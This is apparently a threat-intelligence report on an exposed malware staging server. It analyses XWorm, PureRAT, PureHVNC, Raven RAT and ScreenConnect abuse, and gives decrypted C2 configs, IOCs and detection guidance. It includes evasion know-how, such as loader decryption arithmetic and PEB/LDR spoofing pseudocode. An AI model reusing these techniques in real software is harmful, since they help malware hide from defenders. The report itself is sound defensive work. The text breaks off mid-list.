---
title: "ZeroTrace — Open Directory Exposure at 74.0.42.25"
date: '2026-03-17'
last_updated: '2026-12-02'
revisions:
  - date: '2026-10-17'
    note: "I corrected the XWorm detection anchors in sections 14 and 15. The mutex is set per build and shows up in the triage strings of only one of the seven stubs, so it is not a family anchor, and the stub rule I published, which depended on the panel typo strings, matched none of them. The detection page now carries a rule built on four plaintext status messages that all seven stubs contain. The other findings are unchanged."
  - date: '2026-12-02'
    note: "I lowered the two-person operation reading in the alternative explanations from MODERATE to LOW likelihood and moved it to the LOW list of the confidence summary: a domain-name prefix is a naming pattern and not control evidence. ziadxyzhosting[.]com and ziadverisontwo[.]com are now LOW, hunt only, and off the block list."
detection_page: /hunting-detections/opendirectory-74-0-42-25-20260316-detections/
ioc_feed: /ioc-feeds/opendirectory-74-0-42-25-20260316/
ioc_highlights:
  - value: "185[.]49[.]126[.]140"
    note: "Primary C2: XWorm, PureRAT, PureHVNC, ScreenConnect"
  - value: "74[.]0[.]42[.]25"
    note: "Malware staging server / open directory"
  - value: "adminxyzhosting[.]com"
    note: "ScreenConnect relay domain"
  - value: "chainconnects[.]net"
    note: "Phishing dropper domain"
  - value: "f4b00fbc6a3ce80b474334a3ccaadcf0"
    note: "XWorm V5.6 primary sample (MD5)"
detection_sections:
  - label: "YARA Rules"
    anchor: "#yara-rules"
  - label: "Sigma Rules"
    anchor: "#sigma-rules"
  - label: "Suricata Signatures"
    anchor: "#suricata-signatures"
layout: post
permalink: /reports/zerotrace-74-0-42-25-20260316/
thumbnail: /assets/images/cards/zerotrace-74-0-42-25-20260316.png
category: "MaaS Operation"
hide: true
description: "ZeroTrace's complete MaaS staging server exposed at 74.0.42.25: 4,750 files including four simultaneous RAT families (XWorm, PureRAT, PureHVNC, ScreenConnect), 9.1 million stolen credentials, 500 pre-staged phishing links, and an on-demand ransomware module. Infrastructure confirmed active and undetected for over 16 months at time of discovery."
stix_bundle: /stix/zerotrace-74-0-42-25-20260316.json
---

**Campaign Identifier:** ZeroTrace-MultiFamily-MaaS-74[.]0[.]42[.]25<br>
**Last Updated:** December 2, 2026<br>
**Threat Level:** HIGH

---

## 1. Executive Summary
{: .hl-tier-1}
{: .hl-tab-overview}

ZeroTrace, a named threat actor corroborated by multiple independent security vendors, left their complete staging server open and accessible without authentication. The open directory at `74[.]0[.]42[.]25` exposed 4,750 files: four simultaneous RAT families, 9.1 million stolen credentials, 500 pre-staged phishing links, and an on-demand ransomware module, infrastructure active and undetected for 16+ months as of the analysis date (2026-03-16).

<figure style="text-align: center; margin: 2em 0;">
  <img loading="lazy" src="{{ "/assets/images/OpenDirectory-74.0.42.25/opendir1.png" | relative_url }}" alt="Hunt.io open directory listing at 74[.]0[.]42[.]25 showing 4,750 files totalling 4GB">
  <figcaption><em>Figure 1: <a href="https://hunt.io/">Hunt.io</a> view of the open directory at 74[.]0[.]42[.]25, 4,750 files totalling 4GB hosted on Layer7 Technologies (AS40662). The indexed file tree exposes the operator's complete staging environment: malware toolkit, credential databases, and operator tooling left accessible without authentication.</em></figcaption>
</figure>

Overall the campaign scores 8.8 out of 10, which is HIGH. Full technical capabilities are dissected in §5, the risk table and business impact scenarios sit in §3, and attribution and the operator profile are in §8. The detection anchors, the XWorm stub's plaintext status messages and the PureRAT TCP preamble `\x04\x00\x00\x00`, plus the full IOC feed, are in §14-15.

The threat vector is email phishing. `Attachment.vbs` delivers ScreenConnect, which the operator uses for persistent remote access behind a Social Security Administration PDF decoy. From that foothold they can deploy XWorm for keylogging and ransomware, PureRAT for encrypted C2, or PureHVNC for hidden desktop sessions that make financial account takeover invisible. The BAK3R credential cracker tests the 9.1 million combo list against Office 365. All four C2 services converge on `185[.]49[.]126[.]140`, so blocking that single IP disrupts all four families at once.

**The OPSEC failure created an intelligence windfall.** ZeroTrace accidentally exposed their own C2 panel, full Raven RAT source code, and identity-linked metadata, including operator handle `Steffz` and a Canva account linking to `Stefan Yosifov` (LOW confidence, single source). The operation remains active; 500 pre-generated phishing links have not been distributed as of discovery.

**Primary detection actions:** Block `185[.]49[.]126[.]140` (all ports) and `74[.]0[.]42[.]25`. Deploy detection rules from the [detection file]({{ "/hunting-detections/opendirectory-74-0-42-25-20260316-detections/" | relative_url }}). Full IOC feed: [ioc-feeds/opendirectory-74-0-42-25-20260316-iocs.json]({{ "/ioc-feeds/opendirectory-74-0-42-25-20260316-iocs.json" | relative_url }}).

---


## 2. Key Takeaways
{: .hl-tier-1}
{: .hl-tab-overview}

**1. Four Remote Access Tools on one server: a double-edged sword**  
The consolidation of XWorm, PureRAT, PureHVNC, and ScreenConnect C2 on a single IP (`185[.]49[.]126[.]140`) is an operational security failure by the operator, but it also means that blocking one IP simultaneously disrupts all four malware families. This is the highest-priority blocking action available to defenders.

**2. On-demand ransomware is present, and this is not typical XWorm behavior**
Most commodity XWorm V5.6 deployments are RAT-only; the automated ransomware plugin is a premium-tier add-on not reliably present in cracked builds. Its presence here signals the actor obtained the full-capability builder, not a stripped baseline. The module is ready to push to any active victim with a single operator command, no additional staging required. Any confirmed XWorm infection on this C2 should be treated as a ransomware incident risk, not just a RAT infection.

**3. The specific samples delivering PureRAT are undocumented**  
Two core PureRAT samples (`Faidowra.dll` and `Zvafsyattl.exe`) are absent from public sandbox databases, and the specific `Aspdkzb → Zvafsyattl → Faidowra` chain has not been documented in reviewed public research. The underlying technique (multi-stage ConfuserEx-obfuscated .NET loaders chaining via `Assembly.Load()`) is well established. What is novel is this particular sample set: these files had no prior public documentation. Hash-based detection will not catch them until the IOCs in this report are added to threat intelligence feeds.

**4. The OPSEC failure created an intelligence windfall, but the operation remains active**
The operator's accidental exposure of their C2 panel, full source code, 9.1 million credentials, and identity-linked metadata is a significant analytical opportunity. However, the operator appears unaware of this exposure as of the analysis date. The infrastructure remains active, and 500 pre-generated phishing links have not yet been distributed. The window for defensive action before those links are used is time-limited.

**5. The operator is intermediate-level, but the toolkit capability is professional-grade**
The OPSEC failures (open directory, exposed C2 panel, debug logs in droppers) indicate an intermediate actor. However, the capabilities assembled through MaaS procurement (PureRAT subscription, XWorm cracked builder, ScreenConnect abuse) exceed what the operator could develop independently. The gap between the operator's skill level and the toolkit's capability is itself a threat intelligence signal: MaaS platforms enable actors of lower technical sophistication to deploy threats of higher capability.

---

## 3. Business Risk Assessment 
{: .hl-tier-1}
{: .hl-tab-overview}

### Risk Score

| Risk Factor             | Score            | Business Impact                                                                                       |
| ------------------------ | ---------------- | -------------------------------------------------------------------------------------------------------|
| **Overall Risk**         | **8.8/10, HIGH** | Priority response warranted; active infrastructure; ransomware-ready                                    |
| Data Exfiltration         | 9.5               | Four parallel credential theft channels; 9.1M records already staged; O365 BEC enabled                  |
| System Compromise         | 9.5               | Four simultaneous RAT families; full remote control including hidden desktop sessions                   |
| Ransomware Readiness      | 9.0               | XWorm ransomware module embedded; deployable to any victim on-demand; no additional staging required     |
| Persistence Difficulty    | 7.5               | Registry Run keys + ScreenConnect legitimate software; survives standard malware scans                   |
| Evasion Capability        | 8.5               | Fileless loading, sandbox detection, ScreenConnect allow-listed, reflective PE injection                  |
| Lateral Movement Risk     | 7.5               | USB worm spreading; SOCKS proxy; hidden VNC for invisible account takeover                                |

| Impact Scenario                                  | Likelihood | Explanation                                                                                                                                                                                                                                                                                          |
| ------------------------------------------------ | ---------- | ---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| **Ransomware deployment**                        | HIGH       | XWorm's ENC/DEC ransomware plugin is embedded in the builder and deployable to any active victim without additional staging. Ransom demands are operator-configurable and applied on a per-victim basis. No prior warning or additional infection step required.                                     |
| **Business Email Compromise (BEC)**              | HIGH       | BAK3R credential cracker targets smtp.office365.com with 25 concurrent threads. The operator already has 9.1M credential pairs including a corporate-format 2M-entry list. Successful O365 account access enables wire transfer fraud, payroll diversion, and further phishing from trusted domains. |
| **Invisible account takeover (banking/crypto)**  | HIGH       | PureHVNC and Raven RAT's HVNC operate hidden desktop sessions. The victim has no indication the operator is logged into their browser. Banking and cryptocurrency sessions can be initiated, transfers made, and the session closed with no visible trace to the victim.                            |
| **Cryptocurrency theft via clipboard hijacking** | HIGH       | XWorm's Clipper silently replaces BTC, ETH, and TRC20 wallet addresses when the victim copies them. Any cryptocurrency transaction the victim believes they are sending to a legitimate address is redirected to the operator's wallet.                                                              |
| **Web server compromise via CVE-2025-30406**     | MEDIUM     | The exploit kit targets a specific named ASP.NET application where the operator already obtained the web.config. Organizations running Gladinet CentreStack (pre-patch) or any legacy ASP.NET application with exposed machineKey values face RCE risk.                                              |
| **Lateral movement via USB propagation**         | MEDIUM     | XWorm copies itself as USB.exe to removable drives. In environments where USB drives are shared across workstations (manufacturing, healthcare, field operations), this enables infection spread without network access.                                                                             |
| **Data exfiltration and credential resale**      | HIGH       | The operator's possession of 5.85M likely-valid credential pairs, sourced from a named Telegram data broker, indicates an established pipeline for credential monetization. Credentials harvested from new victims feed the same pipeline.                                                           |


### Operational Impact: If Infection Is Confirmed

For immediate containment, isolate affected systems, block the confirmed C2 IPs, audit and revoke ScreenConnect sessions connected to `adminxyzhosting[.]com:8041`, and rotate credentials for privileged and service accounts reachable from those systems.

For investigation, hunt every IOC in this report across endpoints and network logs, audit ScreenConnect installations for non-corporate relay servers, and examine network connections to `185[.]49[.]126[.]140` and `74.0.42.x`.

For scope assessment, identify affected systems, data accessed, credentials potentially captured by the keylogger or browser theft plugin, and whether the XWorm ransomware module was deployed. Confirm too whether PureHVNC established hidden browser sessions against financial or email accounts.

For ongoing monitoring, watch for reinfection via bulk ScreenConnect links, since 500 pre-generated links remain in circulation, and monitor for BEC indicators from any Office 365 account reachable from an affected system.

---

## 4. What Was Found: Malware Classification 
{: .hl-tier-2}
{: .hl-tab-chain}


| Family                     | Type                              | Samples                            | Confidence                  | C2                               |
| -------------------------- | --------------------------------- | ---------------------------------- | --------------------------- | -------------------------------- |
| **XWorm V5.6**             | RAT + Ransomware module           | 9 (7 stubs + builder + loader)     | DEFINITE                    | 185[.]49[.]126[.]140:5000              |
| **PureRAT v4.1.9**         | MaaS RAT (ProtoBuf/TLS)           | 11 (9 Stage 1 + Stage 2 + Stage 3) | HIGH (88%, 11 signatures)  | 185[.]49[.]126[.]140:56001-56003       |
| **PureHVNC stub**          | Hidden VNC                        | 2 (GUI + victim stub xh.exe)       | DEFINITE                    | 185[.]49[.]126[.]140:8000              |
| **Raven RAT**              | Custom Delphi RAT (~60% complete) | 2 (stub template + operator panel) | DEFINITE                    | Template placeholder (port 8777) |
| **ScreenConnect v23.2.9**  | Legitimate RMM, abused           | 3                                  | DEFINITE                    | adminxyzhosting[.]com:443/8041     |
| **Aspdkzb loader cluster** | Three-stage fileless loader       | 9 Stage 1 variants                 | HIGH                        | Delivers PureRAT v4.1.9          |
| **vlc_boxed.exe**          | DGA-capable unknown family        | 1                                  | INSUFFICIENT (inner family) | DGA, domains not captured       |


The total sample inventory runs to 34 items, 32 binaries and 4 scripts.

The eight primary analysis samples, XClient.exe, Xworm_V5.6.exe, XwormLoader.exe, Aspdkzb.exe, Faidowra.dll, vicTest.exe, Attachment.vbs, and vlc_boxed.exe, along with full SHA256 hashes for all 34 samples, are in the [IOC feed]({{ "/ioc-feeds/opendirectory-74-0-42-25-20260316-iocs.json" | relative_url }}).

On sophistication I put this operator at intermediate. They assemble commodity and MaaS tools (a cracked XWorm builder, a PureRAT subscription), augment them with a novel three-stage fileless loader chain (the Aspdkzb cluster, not publicly documented), and have developed a custom Delphi RAT, Raven RAT, to roughly 60 percent completion. The significant OPSEC failure, exposing the entire toolkit, source code, C2 panel and credential database on an open directory, is inconsistent with a sophisticated organized group.

---

## 5. Technical Capabilities Deep-Dive
{: .hl-tier-3}
{: .hl-tab-chain}

> **Executive Impact Summary:**
>
> - **Business Risk:** HIGH, on-demand ransomware, full remote control, credential theft, BEC-ready
> - **Detection Difficulty:** HIGH, fileless loading, legitimate software abuse, sandbox evasion, ScreenConnect allow-listed by default
> - **Remediation Complexity:** MODERATE, Registry Run persistence (user-space); ScreenConnect may be allow-listed; no firmware-level persistence identified
> - **Key Takeaway:** The consolidation of four RAT C2 services on a single server is both an operational security failure by the threat actor and a defender's advantage, blocking one IP disrupts all four malware families simultaneously.


| Capability                                                                                             | Impact   | Detection Difficulty | Confidence                                |
| ------------------------------------------------------------------------------------------------------ | -------- | -------------------- | ----------------------------------------- |
| Full remote access (4 RATs)                                                                            | CRITICAL | HIGH                 | DEFINITE                                  |
| On-demand ransomware (XWorm ENC/DEC)                                                                   | CRITICAL | HIGH                 | DEFINITE                                  |
| Hidden VNC (4 implementations: PureHVNC, Raven RAT HVNC, XWorm HVNC, ScreenConnect RMM remote desktop) | CRITICAL | HIGH                 | DEFINITE                                  |
| Fileless payload execution (3 chains)                                                                  | HIGH     | HIGH                 | DEFINITE                                  |
| Credential theft (keylogger + browser + wallets)                                                       | CRITICAL | HIGH                 | DEFINITE                                  |
| Clipboard hijacking (crypto addresses)                                                                 | HIGH     | HIGH                 | DEFINITE                                  |
| CVE-2025-30406 server exploitation                                                                     | CRITICAL | MEDIUM               | HIGH                                      |
| HTTP DDoS (20-thread slow-POST)                                                                        | MEDIUM   | MEDIUM               | DEFINITE                                  |
| DNS hijacking (hosts file overwrite)                                                                   | HIGH     | MEDIUM               | DEFINITE                                  |
| USB worm propagation                                                                                   | MEDIUM   | MEDIUM               | DEFINITE                                  |
| DGA-based C2 (vlc_boxed.exe)                                                                           | HIGH     | HIGH                 | HIGH (behavior); INSUFFICIENT (family ID) |


---

### 5a. XWorm V5.6 RAT 

> **Analyst note:** XWorm is a commodity hacking tool distributed on underground forums in cracked form. It gives the attacker complete control of a victim's computer, reading keystrokes, taking screenshots, stealing browser passwords, and encrypting files on demand.

I hold this DEFINITE, from static analysis, with `XClient.exe` fully decompiled and the C2 config decrypted.

**C2 Configuration (AES-256 ECB decryption, key = MD5 of mutex `5tK099W0Z6AMZVxQ`):**


| Field            | Value                                             |
| ---------------- | ------------------------------------------------- |
| C2 Host          | `185[.]49[.]126[.]140`                                  |
| C2 Port          | `5000`                                            |
| AES Session Key  | `<999>` (MD5: `893e4e694d81f732ceede1d259a0055f`) |
| Packet Separator | `<Xwormmm>`                                       |
| Version          | `XWorm V5.6`                                      |
| USB Spread File  | `USB.exe`                                         |
| Mutex            | `5tK099W0Z6AMZVxQ`                                |
| Startup Delay    | 3 seconds                                         |


**Confirmed Capabilities (from full decompilation of `XClient.exe`):**

*Remote Access:*

- Hidden shell execution via `Interaction.Shell(cmd, Hide)`
- URL download and execute via `WebClient.DownloadFile` → `Process.Start`
- Drop and execute from C2: GZip payload → `%TEMP%\[random6][ext]` → `powershell -ExecutionPolicy Bypass`
- **Fileless .NET execution** (`FM` command): `AppDomain.CurrentDomain.Load(bytes)`, zero disk footprint

*Surveillance:*

- Screenshot capture (256×156 JPEG → GZip → Base64 → C2)
- Active window title + victim idle time sent every 10-15 seconds in beacon
- Webcam detection via `avicap32.dll!capGetDriverDescriptionA`
- Process keyword monitoring: fires alert to operator on keyword match in process titles
- Built-in keylogger (offline stub present; runtime-configured)

*Credential Theft:*

- `RunRecovery` plugin method: browser credential and stored data recovery

*Destructive Capabilities:*

- **Ransomware module** (`XWorm.Ransomware.resources`, 103,765 bytes embedded as resource)
  - Delivered via ENC/DEC plugin interface pushed from C2: operator deploys to any active victim at will
  - Default ransom demand: $300 BTC (operator-configurable)
  - State machine prevents accidental double-encryption (`RS` flag)
- **HTTP slow-POST DDoS** (`StartDDos`): 20 threads, `Content-Length: 5235` with no body, 2.5-second hold per connection, loops for operator-specified duration
- **DNS hijacking** (`Shosts`): overwrites `C:\Windows\System32\drivers\etc\hosts`
- **Clipboard hijacking** (Clipper): replaces BTC, ETH, TRC20 wallet addresses in clipboard

*Lateral Movement:*

- USB.exe propagation via `Spread()` flag: copies to all removable drives

*Operator Configuration (runtime, stored at `HKCU\SOFTWARE\XWorm`):*

- `BotToken`, `Botid`: Telegram victim notification (token not in binary; set at runtime)
- `BTC`, `ETH`, `TRC20`: Clipper replacement wallet addresses (set at runtime)
- Sandbox detection: queries `http://ip-api.com/line/?fields=hosting`, exits if running in a hosting/VM environment

This matters because the automated ransomware plugin is not a standard feature of commodity XWorm V5.6 builds, it is a premium-tier add-on absent from many cracked distributions. Its presence confirms the operator obtained the full-capability builder, which places them above the baseline skill threshold of typical XWorm deployments. The module needs no additional staging, because it is already embedded and can be pushed from the operator's panel to any active victim with a single click, so even a low-value initial infection can become a ransomware incident whenever the operator chooses. The AES key seed (`5tK099W0Z6AMZVxQ`) is the same string as the mutex, so the mutex alone in memory is enough to identify the key and decrypt intercepted C2 traffic.

<figure style="text-align: center; margin: 2em 0;">
  <img loading="lazy" src="{{ "/assets/images/OpenDirectory-74.0.42.25/ransomware_capability.png" | relative_url }}" alt="Decompiled XWorm V5.6 ENC plugin handler showing Messages.RS state machine">
  <figcaption><em>Figure 2: Decompiled ENC plugin handler from XWorm V5.6. The operator pushes the 103KB ransomware module to any active victim via a single panel command. The <code>Messages.RS</code> state machine (RS = 1 during encryption, RS = 2 when complete) prevents accidental double-encryption, confirming this is a deliberate, production-ready ransomware implementation embedded in the builder.</em></figcaption>
</figure>

---

### 5b. XwormLoader: 11-Stage Reflective PE Loader 

> **Analyst note:** XwormLoader is a native C++ binary that injects XWorm into memory without writing it to disk, then spoofs its own identity in the Windows process list to resemble a legitimate .NET Framework component, defeating both file-based antivirus and process-enumeration forensics.

I hold this DEFINITE, from static analysis, with `XwormLoader.exe` fully reverse-engineered.

**File:** `XwormLoader.exe` | SHA256: `f5f14b9073f86da926a8ed319b3289b893442414d1511e45177f6915fb4e5478` | 501,816 bytes | Native C++ (MSVC 15.00-16.00)

XwormLoader is an unusual finding in the XWorm ecosystem, which normally relies on pure .NET loading. It implements reflective PE loading (mapping an executable into memory without using the Windows loader) and then patches the process environment to erase its own forensic traces.

**Loading sequence (11 stages):**

1. `main()` calls `FreeConsole()` immediately. Decoy strings ("random number generator", "This is garbage code #0-9") are permanently invisible even if run in a console
2. 292,352 encrypted bytes located at file offset `0x426218`
3. Decryption: `NOT(byte) - 0x3E` per byte (single-pass arithmetic)
4. PE signature validation after decryption
5. Manual PE header and section mapping into allocated memory
6. Base relocation processing: corrects absolute addresses for load address delta
7. Import table resolution: `LoadLibraryA` + `GetProcAddress` for all dependencies
8. Memory page protection assignment per section (execute/read/write as appropriate)
9. **PEB patching**: replaces `PEB->ImageBaseAddress` with injected PE base, masking the real loader
10. **LDR module path spoofing**: writes fake `C:\Windows\Microsoft.NET\Framework\...` path to the loaded module list entry, making the injected module appear to be a legitimate .NET Framework component
11. Thread launch via `CreateThread` on entry point; for .NET payload: temporarily injects a fake .NET Framework path to assist CLR initialization, restores after 100ms

Zero disk writes at any stage. The embedded payload is confirmed .NET.

**Key stages, decompiler evidence:**

Stage 1 decryption loop (decompiler output, VA `0x00401060`):

```asm
NOT each byte          ; bitwise complement
ADD 0x38               ; add 56
SUB 0x76               ; subtract 118  →  net: NOT(byte) - 0x3E per byte
MUL 0xDF               ; result never stored back — dead code / anti-disassembly artifact
```

Stage 9 PEB patching (VA `0x0040145f`):

```c
PEB = fs:[0x30]                              // get Process Environment Block via TEB
edi_7 = PEB->Ldr->InMemoryOrderModuleList   // LDR module list
PEB->ImageBaseAddress = new_base            // PEB+8: report injected PE as process image
LDR_MODULE->DllBase = new_base              // update module list base address
```

Stage 10 LDR path spoof (VA `0x004014a3`):

```c
LDR_MODULE->FullDllName.Buffer = "C:\\Windows\\Microsoft.NET\\Framework\\..."
LDR_MODULE->FullDllName.Length = lstrlenW(path) * 2
// For .NET payloads: restore original after CLR initialization (100ms delay)
LDR_MODULE->FullDllName = restore_original
```

This matters because PEB patching and LDR path spoofing make process-enumeration forensic tools display `C:\Windows\Microsoft.NET\Framework\...` instead of the injected code, defeating tools that would otherwise flag an unsigned module loaded into memory. The mutex alone (`5tK099W0Z6AMZVxQ`) seeds the AES key used to decrypt XWorm's C2 config, so recovering it from memory is enough to decrypt intercepted traffic.

To detect it, use Sysmon Event ID 8 (CreateRemoteThread) or EDR API telemetry for `VirtualAlloc(PAGE_EXECUTE_READWRITE)` followed by `CreateThread`. The decryption byte pattern `F6 D0 2C 3E`, a NOT then a SUB 0x3E, is a unique binary signature.

---

### 5c. PureRAT v4.1.9 and the Aspdkzb Loader Chain 

> **Analyst note:** PureRAT is a subscription RAT delivered here through a three-stage loader chain. Each stage decrypts and reflectively loads the next entirely in memory, never touching the hard drive. The final payload communicates over TLS-encrypted ProtoBuf using a self-signed certificate pinned at build time.

I hold this HIGH at 88 percent, on 11 independent technical signatures matched against published reports from Netresec, Check Point Research, Fortinet and Derp.ca.

**Novel findings (not in any reviewed public report):**

- C2 IP `185[.]49[.]126[.]140`: not attributed to PureRAT in any reviewed public source
- `Faidowra.dll` (Stage 3) and `Zvafsyattl.exe` (Stage 2) hashes not present in web-accessible sandbox databases at analysis date
- Three-stage loader chain `Aspdkzb → Zvafsyattl → Faidowra`: these specific samples and their use as a PureRAT delivery chain are undocumented in public research; the underlying fileless .NET loading technique is well established

**Three-Stage Fileless Loader Chain:**

```
Stage 1: Aspdkzb.exe (ConfuserEx obfuscated, 312–325KB)
         — AES-256 + GZip decrypt of embedded payload
         — Assembly.Load() reflection → Stage 2 in memory (no disk write)

Stage 2: Zvafsyattl.exe (ConfuserEx, 325KB, entropy 7.97)
         — TEA (Tiny Encryption Algorithm) cipher in inner decryption
         — Assembly.Load() + GetExportedTypes reflection → Stage 3 in memory

Stage 3: Faidowra.dll (PureRAT v4.1.9, .NET Reactor 6.x, 770KB)
         — Full RAT payload; connects to 185[.]49[.]126[.]140:56001/56002/56003
```

<figure style="text-align: center; margin: 2em 0;">
  <img loading="lazy" src="{{ "/assets/images/OpenDirectory-74.0.42.25/extremedump.png" | relative_url }}" alt="ExtremeDumper output showing Zvafsyattl.exe and Faidowra.dll loaded in memory inside Aspdkzb-cleaned.exe">
  <figcaption><em>Figure 3: A memory forensics tool (ExtremeDumper) attached to the running <code>Aspdkzb-cleaned.exe</code> (PID 7220) confirms all three stages of the loader chain operating simultaneously in memory, none written to disk at any point. <code>Zvafsyattl.exe</code> is identified at base address <code>0x0000000000000000</code> and <code>Faidowra.dll</code> appears at three separate load addresses (<code>0x572000</code>, <code>0x152FF0</code>, <code>0x42B050</code>). This is direct forensic evidence of the fileless chain: Aspdkzb decrypts and reflectively loads Zvafsyattl, which in turn loads multiple instances of Faidowra.dll entirely in managed memory.</em></figcaption>
</figure>

ConfuserEx is a public .NET obfuscation tool (obfuscator/packer). TEA (Tiny Encryption Algorithm) is a block cipher used in the inner decryption. The `.NET Reactor 6.x` protection on `Faidowra.dll` adds a further layer of commercial obfuscation.

**Config blob: how it is embedded (decompiled C#, `Faidowra_Slayed.dll`):**

```csharp
private static void ConcatFilteredChain()
{
    // Config stored inline as Base64 literal in IL — no external file
    OrderChain.m_ChainSummarizer = (DefinitionChooser)GroupedPredicate.AssessPredicate(
        Convert.FromBase64String("H4sIAAAAAAAEAIWUOc705hGEDSsQIFiCYodKB/i5b85e7vu+Z...")
        // H4sI = GZip magic (1F 8B 08) — blob is Base64(GZip(ProtoBuf))
    );
    // Pinned TLS certificate also extracted from the same config object:
    OrderChain._TesterUser = new X509Certificate2(
        Convert.FromBase64String(OrderChain.m_ChainSummarizer.EncryptSystem));
}
```

The encoding stack: inline Base64 → `Convert.FromBase64String()` → GZip decompress → ProtoBuf deserialize → `DefinitionChooser` config object. The C2 IP, ports, and TLS certificate are all stored in this single blob. No hardcoded strings appear in plaintext IL.

**C2 Configuration (decoded from Base64 → GZip → ProtoBuf config blob):**


| Field                     | Value                                                           |
| ------------------------- | --------------------------------------------------------------- |
| C2 IP                     | `185[.]49[.]126[.]140`                                                |
| C2 Ports                  | `56001`, `56002`, `56003` (tried in sequence on each reconnect) |
| Campaign Tag              | `Default`                                                       |
| TLS Certificate CN        | `Ayzyqztcoa` (auto-generated random 10-char per build)          |
| TLS Certificate Type      | Self-signed, 4096-bit RSA, `NotAfter: 9999-12-31`               |
| TLS Certificate NotBefore | 2024-11-21 19:42:39 UTC                                         |
| Protocol Preamble         | `\x04\x00\x00\x00` (4-byte TCP preamble before TLS handshake)   |
| Protocol Framing          | 4-byte little-endian length prefix on all messages after TLS    |

<figure style="text-align: center; margin: 2em 0;">
  <img loading="lazy" src="{{ "/assets/images/OpenDirectory-74.0.42.25/extractedC2_Ports.png" | relative_url }}" alt="Hex editor showing 185[.]49[.]126[.]140 in config_raw.bin alongside PowerShell ISE decoding ports 56001-56003">
  <figcaption><em>Figure 4: Left, hex editor view of <code>config_raw.bin</code> (the GZip-decompressed ProtoBuf config blob from <code>Faidowra.dll</code>) showing <code>185[.]49[.]126[.]140</code> as plaintext in the raw bytes. Right, PowerShell ISE decoding the varint-encoded port values in the bytes immediately following the IP string. The script output confirms three sequential C2 ports: <code>56001</code>, <code>56002</code>, and <code>56003</code>, the complete C2 connection matrix for this build, extracted directly from the binary without any decryption key.</em></figcaption>
</figure>

**C2 Protocol Architecture:**
Raw TCP `\x04\x00\x00\x00` preamble → TLS (cert pinned to `CN=Ayzyqztcoa`) → 4-byte length-framed ProtoBuf messages. Approximately 84-type ProtoBuf discriminated union (published reports document 86 types, minor build-to-build variance). Random 20-40 second heartbeat interval, exact match to published behavioral signature (Derp.ca, Tier 3).

**Evidence Supporting HIGH Confidence (11 signatures matched):**


| Signature                                     | Source                                  |
| --------------------------------------------- | --------------------------------------- |
| Version string `"4.1.9"` in initial beacon    | Check Point Research (2025)             |
| 4-byte preamble `\x04\x00\x00\x00` before TLS | Netresec (Aug 2025)                     |
| C2 ports 56001/56002/56003                    | Netresec (Aug 2025)                     |
| Base64 → GZip → ProtoBuf config encoding      | Check Point Research, Fortinet, Derp.ca |
| TLS self-signed cert pinning                  | Check Point Research, Netresec          |
| `NotAfter: 9999-12-31`                        | Check Point Research, Netresec          |
| 4-byte little-endian length prefix            | Derp.ca                                 |
| ~84-type ProtoBuf union                       | Derp.ca (86 types, minor variance)     |
| 20-40 second random heartbeat                 | Derp.ca (exact match)                   |
| .NET Reactor 6.x obfuscation                  | Check Point Research, Fortinet          |
| Campaign tag defaulting to `"Default"`        | Derp.ca                                 |


The operator runs the PureCoder ecosystem in full. Both PureRAT (the full RAT, ports 56001-56003) and PureHVNC (the HVNC-only stub `xh.exe`, port 8000) operate simultaneously, both connecting to `185[.]49[.]126[.]140`. They procured two separate PureCoder products and run them in parallel.

This matters because the TLS certificate `NotBefore` date of 2024-11-21 establishes that the PureRAT C2 has been operational since at least then. The certificate was generated on a prior server (`185[.]49[.]126[.]97`) and migrated to `185[.]49[.]126[.]140`, which confirms the infrastructure was pre-staged before weaponization. The four-byte TCP preamble `\x04\x00\x00\x00` is an exceptionally reliable network detection signature, because it appears on the wire before any TLS encryption and is not a standard protocol marker.

---

### 5d. PureHVNC: Hidden Desktop Control 

> **Analyst note:** HVNC (Hidden Virtual Network Computing) creates an invisible second desktop on the victim's machine. The attacker logs into banking, cryptocurrency, and email accounts in this hidden session while the victim's visible screen remains undisturbed. No alert fires because the hidden desktop is a legitimate Windows component.

I hold this DEFINITE, with `PureRAT.exe` carrying the internal name `PureHVNC_GUI` confirmed from the config file, and the `xh.exe` C2 address hardcoded.

**Components:**

- `PureRAT.exe` (82.9MB): PureHVNC operator GUI (PureBasic outer shell, BoxedApp SDK virtual filesystem, DNGuard inner protection). The 75.9MB `.rsrc` section contains a virtual filesystem. Internal name: `PureHVNC_GUI`.
- `xh.exe` (62,464 bytes): VB.NET victim stub; C2 hardcoded to `185[.]49[.]126[.]140:8000`; references internal component `PHVNC.exe`

BoxedApp SDK is a commercial virtual filesystem toolkit that bundles multiple executables and assets into a single binary. DNGuard is a .NET obfuscation/protection product.

This matters because the same IP (`185[.]49[.]126[.]140`) appears hardcoded across three binaries from different families, XWorm on port 5000, PureRAT on ports 56001-56003, and PureHVNC on port 8000, which confirms single-operator control through one consolidated C2 server. Blocking that IP disrupts all three families simultaneously. Because the hidden desktop operates as a legitimate Windows component, most endpoint detection solutions do not flag HVNC activity, so behavioral detections for unexpected `CreateDesktop()` calls are the reliable path.

<figure style="text-align: center; margin: 2em 0;">
  <img loading="lazy" src="{{ "/assets/images/OpenDirectory-74.0.42.25/xh_exe.webp" | relative_url }}" alt="Decompiled xh.exe PureHVNC stub showing hardcoded C2 IP 185[.]49[.]126[.]140 and HVNC.StartHVNC call">
  <figcaption><em>Figure 5: Decompiled <code>xh.exe</code> (the PureHVNC victim stub) with the hardcoded C2 address <code>185[.]49[.]126[.]140</code> highlighted. The same IP appears hardcoded across three separate binaries from different malware families (XWorm (port 5000), PureRAT (ports 56001-56003), and PureHVNC (port 8000)) directly confirming a single operator controls all three families through one consolidated C2 server. The <code>HVNC.StartHVNC()</code> call initiates the hidden desktop session using those hardcoded parameters.</em></figcaption>
</figure>

---

### 5e. Raven RAT: Custom Delphi C2 

> **Analyst note:** Raven RAT is a custom C2 tool built by the operator in Delphi, approximately 60% complete. Despite its unfinished state it already implements keylogging, hidden desktop control, cryptocurrency wallet theft, and remote shell, alongside the operator's own C2 panel accidentally uploaded to the same server.

I hold this DEFINITE, with the full source code recovered from the open directory and the operator panel `vicTest.exe` accidentally uploaded alongside it.

It is written in Embarcadero Delphi 12.0 Athens Enterprise, a commercial IDE that has to be bought.

**Confirmed Capabilities (from source code + binary decompilation):**

- System survey beacon (opcode `0x49`): hardware and software inventory
- Keylogger: `GetAsyncKeyState(0x0D/0x01)` polling on Enter key and left mouse click
